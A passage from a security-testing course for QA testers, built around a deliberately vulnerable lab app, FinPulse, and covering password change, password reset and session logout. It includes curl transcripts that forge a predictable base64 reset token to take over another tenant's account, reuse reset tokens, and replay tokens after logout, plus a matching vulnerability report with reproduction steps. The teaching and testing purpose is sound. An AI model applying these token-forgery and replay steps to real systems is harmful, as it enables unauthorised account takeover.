  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"currentPassword":"Alpha#2026","newPassword":"Alpha#2026-Rotated!"}'
{"message":"Password changed. All sessions were signed out."}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/profile" -H "Authorization: Bearer $T2"
{"error":"unauthorized","message":"Token revoked"}
HTTP 401

qa@finpulse-lab:~$ for pw in 'Alpha#2026' 'Alpha#2026-Rotated!'; do curl -s -o \
  /dev/null -w "login with $pw -> %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  "{\"email\":\"alice@alpha.finpulse.test\",\"password\":\"$pw\"}"; done
login with Alpha#2026 -> 401
login with Alpha#2026-Rotated! -> 200
```

- **Without the current password:** vulnerable → `200 {"message":"Password changed"}`; the password really changed. Secure → `400 currentPassword and newPassword are required`.
- **Wrong current password (`ghicit`, Romanian for "guessed"):** vulnerable → `200` (the field is ignored completely); secure → `400 {"error":"invalid_credentials","message":"Current password is incorrect"}`.
- **New password `Password123!`:** vulnerable → `200` (no policy); secure → `400 {"error":"weak_password",…}`.
- **The correct change:** both → `200`, but the secure message says explicitly what happened: `Password changed. All sessions were signed out.`
- **The second session (`T2`):** vulnerable → `200` with Alice's profile: the attacker who had `T2` stays inside. Secure → `401 {"error":"unauthorized","message":"Token revoked"}`.
- **The login:** in both modes the old password gives `401` and the new one `200`. Careful with the interpretation: in vulnerable mode, the final "new" password is `Alpha#2026-Rotated!` only because the last request overwrote it; along the way, the account had three different passwords, set without any proof.
:::

::: warning 🕵️ Tester's Eye: Do not forget the "other doors" to the same action
The same three controls must exist on **every** flow that changes an authentication factor or the recovery data: changing the e-mail address (the new address becomes the reset channel!), changing the phone number for SMS, disabling MFA, generating recovery codes, adding a passkey. An attacker with a stolen session does not change the password if he can directly change the recovery e-mail and then request a reset. In the test matrix, each of these flows gets its own row.
:::

## Chapter 4: The password reset – the back door of authentication 📨

::: info 🧠 Perspective
A password reset is, by definition, a way into the account **without a password**. All that protects it is a temporary secret (a link or a code) sent over a channel that, we assume, only the owner controls. If the secret is predictable, reusable, never expires or also appears in the API response, the reset becomes the shortest path to any account.
:::

### 4.1 Anatomy of a safe reset flow

![Fig. 7 — The reset flow: vulnerable vs. secure mode of FinPulse](/images/sessions/security-testing-owasp/sec_s3_en/fig07_reset_flow.png)
<span class="image-caption">**Fig. 7** — The reset flow: vulnerable vs. secure mode of FinPulse:</span>

- **The request** (`POST /api/v1/auth/forgot`): the response is **identical** for an existing and for a non-existent account (`If the account exists, a reset link was sent`), otherwise the form becomes an enumeration oracle. Every new request invalidates the previously issued tokens: the user has at most **one** valid link.
- **Generation:** a random token from the cryptographic generator (in secure FinPulse, 32 random bytes = 64 hex characters), not derived from known data (e-mail, time, id).
- **Storage:** the server keeps only the token's **hash** (SHA-256), together with the user, the expiry time (15 minutes) and a "used" flag. A copy of the database yields no usable tokens.
- **Delivery:** **only** over the user's channel (e-mail). In the lab, the "e-mail" lands in `GET /__lab/mailbox?to=<email>`; never in the API response.
- **Use** (`POST /api/v1/auth/reset`): a valid, unused, unexpired token + a new password that meets the policy → the password changes, the token becomes "used", every other reset token of the user is invalidated, and every existing session is revoked (`tokenVersion++`). The same invalidation happens on a password change.
- In **vulnerable** mode, the token is `base64("<email>:<Unix minute>")`, it is returned in the `debugToken` field, it never expires and can be used any number of times; for a non-existent e-mail, the response is `404 User not found`.
- **Bottom line:** each of the five stages is a separate test case. A single "no" is enough for an account takeover.

### 4.2 Lab: the password reset step by step

::: info 🧪 FinPulse Lab: password reset, vulnerable vs. secure
The script `s3_06_reset.sh` requests a reset for Alice and for a non-existent account, decodes `debugToken`, **builds by hand** a token for Bob (Org Beta) without any access to his e-mail, tries to use it, reuses Alice's token twice, then reads the lab inbox and checks the reuse of the e-mailed tokens.

```console
# CI 48085329303 · vulnerable · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/forgot" -H 'Content-Type: application/json' \
  -d '{"email":"alice@alpha.finpulse.test"}'
{"message":"Reset link sent","debugToken":"YWxpY2VAYWxwaGEuZmlucHVsc2UudGVzdDoyOTk0NTY4N
g=="}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/forgot" -H 'Content-Type: application/json' \
  -d '{"email":"nobody@alpha.finpulse.test"}'
{"error":"not_found","message":"User not found"}
HTTP 404

qa@finpulse-lab:~$ DEBUG=$(curl -s -X POST \
  "http://localhost:3000/api/v1/auth/forgot" -H 'Content-Type: application/json' \
  -d '{"email":"alice@alpha.finpulse.test"}' | sed -n \
  's/.*"debugToken":"\([^"]*\)".*/\1/p'); echo "debugToken=$DEBUG"; printf '%s' \
  "$DEBUG" | base64 -d; echo
debugToken=YWxpY2VAYWxwaGEuZmlucHVsc2UudGVzdDoyOTk0NTY4Ng==
alice@alpha.finpulse.test:29945686

qa@finpulse-lab:~$ FORGED=$(printf 'bob@beta.finpulse.test:0' | base64); echo \
  "$FORGED"
Ym9iQGJldGEuZmlucHVsc2UudGVzdDow

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$FORGED\",\"newPassword\":\"Hacked-in-QA-lab-1\"}"
{"message":"Password updated"}
HTTP 200

qa@finpulse-lab:~$ curl -s -o /dev/null -w \
  "login bob with the new password -> %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"bob@beta.finpulse.test","password":"Hacked-in-QA-lab-1"}'
login bob with the new password -> 200

qa@finpulse-lab:~$ for n in 1 2; do curl -s -w " -> HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$DEBUG\",\"newPassword\":\"Alpha#2026-Reuse-0$n\"}"; done
{"message":"Password updated"} -> HTTP 200
{"message":"Password updated"} -> HTTP 200

qa@finpulse-lab:~$ curl -s \
  "http://localhost:3000/__lab/mailbox?to=alice@alpha.finpulse.test" | sed -E \
  's/([0-9a-f]{8})[0-9a-f]{56}/\1…/g'; echo
{"to":"alice@alpha.finpulse.test","count":0,"messages":[]}

qa@finpulse-lab:~$ RT1=$(curl -s \
  "http://localhost:3000/__lab/mailbox?to=alice@alpha.finpulse.test" | grep -o \
  '"token":"[0-9a-f]\{64\}"' | head -n 1 | cut -d'"' -f4); RT2=$(curl -s \
  "http://localhost:3000/__lab/mailbox?to=alice@alpha.finpulse.test" | grep -o \
  '"token":"[0-9a-f]\{64\}"' | tail -n 1 | cut -d'"' -f4); echo \
  "RT1=${RT1:0:8}… RT2=${RT2:0:8}…"
RT1=… RT2=…

qa@finpulse-lab:~$ for n in 1 2; do curl -s -w " -> HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$RT2\",\"newPassword\":\"Alpha#2026-Reset-0$n\"}"; done
{"error":"invalid_token","message":"Reset token is invalid"} -> HTTP 400
{"error":"invalid_token","message":"Reset token is invalid"} -> HTTP 400

qa@finpulse-lab:~$ curl -s -w " -> HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$RT1\",\"newPassword\":\"Alpha#2026-Reset-03\"}"
{"error":"invalid_token","message":"Reset token is invalid"} -> HTTP 400
```

The same requests against the secure mode:

```console
# CI 48085329303 · secure · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/forgot" -H 'Content-Type: application/json' \
  -d '{"email":"alice@alpha.finpulse.test"}'
{"message":"If the account exists, a reset link was sent"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/forgot" -H 'Content-Type: application/json' \
  -d '{"email":"nobody@alpha.finpulse.test"}'
{"message":"If the account exists, a reset link was sent"}
HTTP 200

qa@finpulse-lab:~$ DEBUG=$(curl -s -X POST \
  "http://localhost:3001/api/v1/auth/forgot" -H 'Content-Type: application/json' \
  -d '{"email":"alice@alpha.finpulse.test"}' | sed -n \
  's/.*"debugToken":"\([^"]*\)".*/\1/p'); echo "debugToken=$DEBUG"; printf '%s' \
  "$DEBUG" | base64 -d; echo
debugToken=


qa@finpulse-lab:~$ FORGED=$(printf 'bob@beta.finpulse.test:0' | base64); echo \
  "$FORGED"
Ym9iQGJldGEuZmlucHVsc2UudGVzdDow

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$FORGED\",\"newPassword\":\"Hacked-in-QA-lab-1\"}"
{"error":"invalid_token","message":"Reset token is invalid or expired"}
HTTP 400

qa@finpulse-lab:~$ curl -s -o /dev/null -w \
  "login bob with the new password -> %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"bob@beta.finpulse.test","password":"Hacked-in-QA-lab-1"}'
login bob with the new password -> 401

qa@finpulse-lab:~$ for n in 1 2; do curl -s -w " -> HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$DEBUG\",\"newPassword\":\"Alpha#2026-Reuse-0$n\"}"; done
{"error":"invalid_token","message":"Reset token is invalid or expired"} -> HTTP 400
{"error":"invalid_token","message":"Reset token is invalid or expired"} -> HTTP 400

qa@finpulse-lab:~$ curl -s \
  "http://localhost:3001/__lab/mailbox?to=alice@alpha.finpulse.test" | sed -E \
  's/([0-9a-f]{8})[0-9a-f]{56}/\1…/g'; echo
{"to":"alice@alpha.finpulse.test","count":2,"messages":[{"to":"alice@alpha.finpulse.test
","subject":"FinPulse – resetare parolă / password reset","token":"59bf3e95…","link":"/r
eset-password?token=59bf3e95…","sentAt":"2026-12-08T14:46:46.221Z"},{"to":"alice@alpha.f
inpulse.test","subject":"FinPulse – resetare parolă / password reset","token":"fb32253e…
","link":"/reset-password?token=fb32253e…","sentAt":"2026-12-08T14:46:46.237Z"}]}

qa@finpulse-lab:~$ RT1=$(curl -s \
  "http://localhost:3001/__lab/mailbox?to=alice@alpha.finpulse.test" | grep -o \
  '"token":"[0-9a-f]\{64\}"' | head -n 1 | cut -d'"' -f4); RT2=$(curl -s \
  "http://localhost:3001/__lab/mailbox?to=alice@alpha.finpulse.test" | grep -o \
  '"token":"[0-9a-f]\{64\}"' | tail -n 1 | cut -d'"' -f4); echo \
  "RT1=${RT1:0:8}… RT2=${RT2:0:8}…"
RT1=59bf3e95… RT2=fb32253e…

qa@finpulse-lab:~$ for n in 1 2; do curl -s -w " -> HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$RT2\",\"newPassword\":\"Alpha#2026-Reset-0$n\"}"; done
{"message":"Password updated"} -> HTTP 200
{"error":"invalid_token","message":"Reset token is invalid or expired"} -> HTTP 400

qa@finpulse-lab:~$ curl -s -w " -> HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$RT1\",\"newPassword\":\"Alpha#2026-Reset-03\"}"
{"error":"invalid_token","message":"Reset token is invalid or expired"} -> HTTP 400
```

- **The response to `forgot`:** vulnerable → `200 {"message":"Reset link sent","debugToken":"…"}` for Alice and `404 {"error":"not_found","message":"User not found"}` for the non-existent account (enumeration + leaked token). Secure → `200 {"message":"If the account exists, a reset link was sent"}` in both cases.
- **Decoding:** `debugToken` decoded from Base64 gives `alice@alpha.finpulse.test:<number>`; the number is the current Unix minute. The token contains no secret at all.
- **The token built for Bob** (`base64("bob@beta.finpulse.test:0")`) is accepted by the vulnerable mode: `200 {"message":"Password updated"}`, and Bob's login with the password chosen by the "attacker" succeeds. This is an **account takeover without any interaction with the victim**, across different tenants. Secure → `400 {"error":"invalid_token","message":"Reset token is invalid or expired"}`, and the login with the "new" password gives `401`.
- **Reuse:** in vulnerable mode, the same `debugToken` works twice in a row (`200`, `200`). In secure mode, the `debugToken` loop gets `400`, `400`: the variable is empty (`debugToken=`), because the token no longer appears in the response. The token from the second e-mail (`RT2`), used twice, gives `200`, then `400`: it is single-use.
- **The inbox:** in vulnerable mode it is empty (`count: 0`, the tokens are not sent anywhere, only returned), so `RT1` and `RT2` are empty and the last three requests get `400 Reset token is invalid`: not a protection, just a missing token. In secure mode it contains **two** messages for Alice (we requested a reset twice), each with its own 64-hex-character token and the link `/reset-password?token=…`.
- **The last request (`RT1`, the token from the first e-mail, after `RT2` was used):** in secure mode it answers `400 {"error":"invalid_token","message":"Reset token is invalid or expired"}`. The user has at most one valid link: issuing a new token invalidates the older ones, and a reset or a password change invalidates all of them. This behaviour is the fix for finding FP-SEC-306 (the box below).
:::

::: warning 🐞 QualiAdept Vulnerability Report
**FP-SEC-302 – The password reset token is predictable (`base64(email:minute)`), is returned in the API response and can be reused; anyone can take over any account**

| Field | Value |
|---|---|
| Classification | OWASP A07:2021 Identification and Authentication Failures / A07:2025 Authentication Failures · API2:2023 Broken Authentication · CWE-640 Weak Password Recovery Mechanism for Forgotten Password · CWE-330 Use of Insufficiently Random Values · WSTG-ATHN-09 · ASVS 5.0 V6 |
| Severity | **9.3 Critical** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` |
| Proposed priority | P0 – takeover of any account, including in another tenant, without an own account and without the victim's interaction |
| Environment | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000` |
| Accounts used | none for the attack; `tenantB_user` (bob@beta.finpulse.test) as the victim |

**Steps to reproduce:**

1. `POST /api/v1/auth/forgot` with `{"email":"alice@alpha.finpulse.test"}` → the response contains `debugToken`; decoded from Base64 it is `alice@alpha.finpulse.test:<Unix minute>`.
2. Build locally `base64("bob@beta.finpulse.test:0")` = `Ym9iQGJldGEuZmlucHVsc2UudGVzdDow`.
3. `POST /api/v1/auth/reset` with `{"token":"Ym9iQGJldGEuZmlucHVsc2UudGVzdDow","newPassword":"Hacked-in-QA-lab-1"}` → `200 {"message":"Password updated"}`.
4. `POST /api/v1/auth/login` as Bob with the password `Hacked-in-QA-lab-1` → `200` + token.
5. Repeat step 3 with the same token → `200` again (reusable token, no expiry).

**Expected result:** `forgot` answers identically for any e-mail and does not return the token; the token is random, stored as a hash, single-use, expires in 15–30 minutes; an invented token is rejected with `400`.

**Actual result:** the token is derived from public data, appears in the response, never expires, is reusable; Bob's password was changed by an actor without an account (evidence: the `s3_06_reset` transcript in 4.2, the tests `forgot-password: same answer…` and `reset token is random, single-use` in `authentication.spec.ts`, failing in the `vulnerable` project).

**Impact:** takeover of any account on the platform, including the administrator accounts of any tenant, with access to all of the organisation's financial data; the legitimate user is locked out.

**Remediation:** a 32-byte token from a CSPRNG (`crypto.randomBytes(32)`), stored only as SHA-256, with `userId`, a 15-minute expiry and a used flag; delivery by e-mail only; identical response to `forgot`; on use: the password policy, marking the token as used, invalidating **all** other reset tokens of the user and revoking the sessions; rate limiting on `forgot` and on `reset`.

**Retest:** in `FINPULSE_MODE=secure`, the invented token is rejected (`400 Reset token is invalid or expired`), `forgot` answers generically, the token from the e-mail works only once → **fixed (verified)**. The first retest uncovered a related defect, FP-SEC-306 (older tokens stayed valid), reported separately, fixed in lab v4 and successfully retested (the box below).
:::

> 💡 Did you know? The vector has `PR:N` (the attacker needs no account at all) and `UI:N` (the victim does nothing). If the token had been random but merely returned in the API response (without being predictable), the attack would have had the same impact: anyone requesting a reset for the victim's address gets the token in the response. Predictability and exposure are two separate defects; report both in the same report, as distinct steps.

::: danger ⚖️ Authorised environments only
"Building" a token for another user is, outside the lab, exactly the definition of unauthorised access. On a real staging environment you test the reset only on **your own test accounts**, with test inboxes (Mailpit, MailHog, a test domain), and you never try to guess tokens for real colleagues' or customers' accounts.
:::

::: warning 🕵️ Tester's Eye: FP-SEC-306, from "found" to "retest passed"
The script's last request has a history worth telling, because it is exactly the lifecycle of a real finding:

1. **Found.** On the lab's first CI run (run 48079511564, commit `327ac1c`), the same request with `RT1` got `{"message":"Password updated"} -> HTTP 200` in secure mode: the token from the first e-mail stayed valid after the password had already been reset with the second one.
2. **Reported.** The finding went into the register in 8.1 as FP-SEC-306, **2.3 Low** (`AT:P`, `UI:P`: the attacker would need an older e-mail of the victim), together with a Playwright test that described the correct behaviour and failed on the "fixed" build.
3. **Fixed.** Commit `175f143` (lab v4) adds the function `invalidateResetTokens(userId)` to `lab/src/routes/auth.js`, called on `POST /auth/forgot` (before the new token is stored, so only the newest link is valid), on a successful `POST /auth/reset` and on a successful `POST /auth/change-password` (where `tokenVersion++` still revokes the sessions as well). The vulnerable mode is unchanged.
4. **Retest passed.** The **unchanged** script `s3_06_reset.sh` now ends with `400 Reset token is invalid or expired` (the transcript above, run 48085329303). The three FP-SEC-306 tests in `session-hardening.spec.ts` (8.3) pass in the `secure` project (security-gates, run 48085329083) and fail "as expected" in the `vulnerable` project (vulnerable-demo, run 48085329363).

The rule to keep: the retest uses the **same** evidence that showed the defect (the same script, the same request), plus at least one new test for the variants the fix had to cover (here: a new link issued without a reset, and the password change).
:::

### 4.3 Short codes (OTP, SMS) and magic links

Many mobile applications use a **6-digit code** instead of a link. The search space is small (a million values), so the whole security moves to **attempt limiting**: a small number of attempts per code (3–5), after which the code is invalidated, plus a limit per account and per IP, plus a short expiry. The Instagram incident in the Bonus (B.2) shows what happens when the limit exists only per IP. For "magic links" (password-less login by e-mail) the same rules as for reset apply: random, single-use, short expiry and, ideally, bound to the browser from which it was requested.

## Chapter 5: The session lifecycle and the `fp_session` cookie 🍪

::: info 🧠 Perspective
A session has a birth (login), a life (authenticated requests, possibly refresh) and a death (logout, expiry, revocation). Functional testing usually checks only the birth: "after login I land on the dashboard". Security testing mainly checks the **death**: after logout, after a password change, after inactivity, is the session really worth nothing any more, on the server, not just in the browser?
:::

### 5.1 The five moments you test

![Fig. 8 — The session lifecycle and the test for each transition](/images/sessions/security-testing-owasp/sec_s3_en/fig08_session_lifecycle.png)
<span class="image-caption">**Fig. 8** — The session lifecycle and the test for each transition:</span>

- **Creation (login):** a **new** identifier is issued on every authentication (in FinPulse, a new UUID `jti`). If the application keeps the identifier it received before login, it is vulnerable to **session fixation** (WSTG-SESS-03, CWE-384).
- **Use:** every request verifies the token (signature, expiry, revocation). Role and tenant are read from the database, not from the token (Chapter 6).
- **Idle and absolute expiry:** the FinPulse access token lives 15 minutes (`exp` = issue time + 900 seconds, cookie `Max-Age=900`). Applications with a *refresh token* also have an absolute lifetime (for example 8–12 hours for a financial application), after which the password is required again.
- **Logout:** the server **revokes** the token (in secure FinPulse, the `jti` goes onto a revocation list) and deletes the cookie. Deleting it only in the browser is not a logout.
- **Security events:** password change, reset, account deactivation, role change revoke all of the user's sessions (`tokenVersion++`).
- **Bottom line:** for each transition, the test has the same structure: capture the credential **before**, trigger the event, resend the credential **after** and expect `401`.

### 5.2 The session cookie: each attribute stops an attack

![Fig. 9 — Anatomy of the Set-Cookie header: the attribute and the attack it stops](/images/sessions/security-testing-owasp/sec_s3_en/fig09_cookie_anatomy.png)
<span class="image-caption">**Fig. 9** — Anatomy of the Set-Cookie header: the attribute and the attack it stops:</span>

- **`HttpOnly`:** the page's JavaScript cannot read the cookie (`document.cookie`). An XSS (Session 6) can no longer steal the session directly. CWE-1004.
- **`Secure`:** the cookie travels only over HTTPS. Browsers also accept `Secure` on `http://localhost`, which is why the lab can use it. CWE-614.
- **`SameSite=Lax`** (or `Strict`): the browser does not send the cookie with cross-site `POST` requests, the first line of defence against CSRF (Session 6). CWE-1275.
- **`Max-Age` / `Expires`:** the lifetime in the browser; short for privileged sessions. A cookie without them is a session cookie (it disappears when the browser closes, but modern browsers often restore sessions).
- **`Path`, `Domain`:** how widely it is sent. A `Domain=.finpulse.example` sends it to every subdomain, including a vulnerable one; without `Domain`, the cookie stays on the exact host. The `__Host-` prefix enforces `Secure`, `Path=/` and the absence of `Domain`.
- **Bottom line:** in the report, do not write "insecure cookie"; write **which** attribute is missing and **which attack** its absence allows.

> 💡 Did you know? The same principle, "a foreign page must not send requests on your behalf", also applies to the login form (*login CSRF*: the attacker silently signs you in to **their** account, and the data you then enter ends up with them). In secure FinPulse (lab v4), the `/login` page sets the `fp_csrf` cookie (`HttpOnly; Secure; SameSite=Strict`) and puts the token into the form's hidden `csrf_token` field; `login`, `forgot` and `reset` check the token when it is sent and require it for form-encoded bodies. A form-encoded login without a token gets `403` (transcript `s6_07_csrf_api.secure.txt`: `login form-encoded fără token -> HTTP 403` [form-encoded login without token]), while the JSON clients in this session's scripts are not affected: a cross-origin JSON request would need a CORS preflight, which the origin allowlist blocks. The details are in Session 6.

::: info 🧪 FinPulse Lab: the cookie and the token, vulnerable vs. secure
The script `s3_03_cookie_jwt.sh` shows the `Set-Cookie` header from the login (the token is shortened with `short`), decodes the JWT header and payload **locally** and checks that two consecutive logins get different `jti`s.

```console
# CI 48085329303 · vulnerable · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ curl -s -D - -o /dev/null -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test","password":"Alpha#2026"}' | grep -i \
  '^set-cookie' | short
Set-Cookie: fp_session=eyJhbGciO…; Path=/

qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ jwt_part "$TOKEN" 1
{"alg":"HS256","typ":"JWT"}

qa@finpulse-lab:~$ jwt_part "$TOKEN" 2
{"sub":"1001","tid":"t-alpha","role":"analyst","ver":0,"jti":"163507e3-ac58-417c-a721-2d
ac169e1b2d","iat":1796741199,"exp":1796742099,"iss":"finpulse","aud":"finpulse-api"}

qa@finpulse-lab:~$ T2=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  a=$(jwt_part "$TOKEN" 2 | sed -n 's/.*"jti":"\([^"]*\)".*/\1/p'); b=$(jwt_part \
  "$T2" 2 | sed -n 's/.*"jti":"\([^"]*\)".*/\1/p'); [ -n "$a" ] && [ "$a" != "$b" \
  ] && echo "new jti on every login: OK (${a:0:8}… / ${b:0:8}…)"
new jti on every login: OK (163507e3… / 92d57816…)
```

The same requests against the secure mode:

```console
# CI 48085329303 · secure · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ curl -s -D - -o /dev/null -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test","password":"Alpha#2026"}' | grep -i \
  '^set-cookie' | short
Set-Cookie: fp_session=eyJhbGciO…; Max-Age=900; Path=/; Expires=Tue, 08 Dec 2026 15:01:4
0 GMT; HttpOnly; Secure; SameSite=Lax

qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ jwt_part "$TOKEN" 1
{"alg":"HS256","typ":"JWT"}

qa@finpulse-lab:~$ jwt_part "$TOKEN" 2
{"sub":"1001","tid":"t-alpha","role":"analyst","ver":0,"jti":"677195f4-7059-467f-8cb6-ab
cc5c418d29","exp":1796742100,"iss":"finpulse","aud":"finpulse-api"}

qa@finpulse-lab:~$ T2=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  a=$(jwt_part "$TOKEN" 2 | sed -n 's/.*"jti":"\([^"]*\)".*/\1/p'); b=$(jwt_part \
  "$T2" 2 | sed -n 's/.*"jti":"\([^"]*\)".*/\1/p'); [ -n "$a" ] && [ "$a" != "$b" \
  ] && echo "new jti on every login: OK (${a:0:8}… / ${b:0:8}…)"
new jti on every login: OK (677195f4… / aa96cd78…)
```

- **The cookie:** vulnerable → `Set-Cookie: fp_session=eyJhbGciO…; Path=/`, without any protective attribute. Secure → `fp_session=eyJhbGciO…; Max-Age=900; Path=/; Expires=<date>; HttpOnly; Secure; SameSite=Lax` (the order is the one in which Express writes the attributes).
- **The JWT header:** `{"alg":"HS256","typ":"JWT"}` in both modes. The difference is not visible in the token, but in **how the server verifies it** (Chapter 6).
- **The payload:** the same claims in both modes: `sub` (`"1001"`), `tid` (`"t-alpha"`), `role` (`"analyst"`), `ver` (`0`), `jti`, `exp` (issue time + 900 seconds), `iss` (`"finpulse"`), `aud` (`"finpulse-api"`). A small difference: the vulnerable token also has `iat`, the secure one does not, because the lab signs with `jsonwebtoken` and the `noTimestamp: true` option, which removes `iat`. It is not a security problem, but an automated test that computes `exp - iat` would fail (that is why the test in 8.3 compares `exp` with the clock). No password, no secret: correct.
- **A new `jti` on every login:** both modes print `new jti on every login: OK`. Rotating the identifier on authentication works even in vulnerable mode; not every bug is present everywhere, and a good report also says what **passed**.
:::

### 5.3 Logout and server-side revocation

::: info 🧪 FinPulse Lab: logout, vulnerable vs. secure
The script `s3_04_logout.sh` logs in as Alice, reads the profile, logs out and resends the **same** token, first in the `Authorization` header, then in the `fp_session` cookie.

```console
# CI 48085329303 · vulnerable · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/profile" -H "Authorization: Bearer $TOKEN"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200

qa@finpulse-lab:~$ curl -si -X POST "http://localhost:3000/api/v1/auth/logout" -H \
  "Authorization: Bearer $TOKEN" | grep -iE '^(HTTP|set-cookie)|^\{'
HTTP/1.1 200 OK
Set-Cookie: fp_session=; Path=/; Expires=Thu, 01 Jan 1970 00:00:00 GMT
{"message":"Logged out"}

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/profile" -H "Authorization: Bearer $TOKEN"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/profile" -H "Cookie: fp_session=$TOKEN"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200
```

The same requests against the secure mode:

```console
# CI 48085329303 · secure · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/profile" -H "Authorization: Bearer $TOKEN"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200

qa@finpulse-lab:~$ curl -si -X POST "http://localhost:3001/api/v1/auth/logout" -H \
  "Authorization: Bearer $TOKEN" | grep -iE '^(HTTP|set-cookie)|^\{'
HTTP/1.1 200 OK
Set-Cookie: fp_session=; Path=/; Expires=Thu, 01 Jan 1970 00:00:00 GMT; HttpOnly; Secure
; SameSite=Lax
{"message":"Logged out"}

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/profile" -H "Authorization: Bearer $TOKEN"
{"error":"unauthorized","message":"Token revoked"}
HTTP 401

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/profile" -H "Cookie: fp_session=$TOKEN"
{"error":"unauthorized","message":"Token revoked"}
HTTP 401
```

- **Before logout:** both → `200` with Alice's profile.
- **The logout:** both → `200 {"message":"Logged out"}` and a `Set-Cookie: fp_session=; …; Expires=Thu, 01 Jan 1970 00:00:00 GMT` that deletes the cookie in the browser. From the UI, the two modes look **identical**.
- **After logout:** vulnerable → `200` with the profile, through the header and through the cookie: the token copied before logout keeps working. Moreover, the vulnerable mode **does not check `exp` either**, so the token stays valid forever. Secure → `401 {"error":"unauthorized","message":"Token revoked"}` on both channels.
- **Bottom line:** a logout that only deletes the cookie is a cosmetic button. The test needs a client that does **not** honour `Set-Cookie` (curl, Postman, a script), i.e. exactly what an attacker would use.
:::

::: warning 🕵️ Tester's Eye: HAR files, logs and "forgotten" tokens
Where do the tokens you test after logout really end up? In **HAR files** exported from DevTools and attached to support tickets (the 2023 Okta incident started exactly there), in access logs when the token is put in the URL (`?token=…`, Session 7), in the Postman history synced to the cloud, in screenshots. Therefore: (1) when you attach a HAR to a bug, **remove** the `Authorization` and `Cookie` headers (recent DevTools versions have a "sanitized" export option; still check the file), (2) test that logout and expiry really revoke, because tokens always leak somewhere.
:::

![Photo 3 — A festival access wristband](/images/sessions/security-testing-owasp/photos/sec_s3_wristband.jpg)
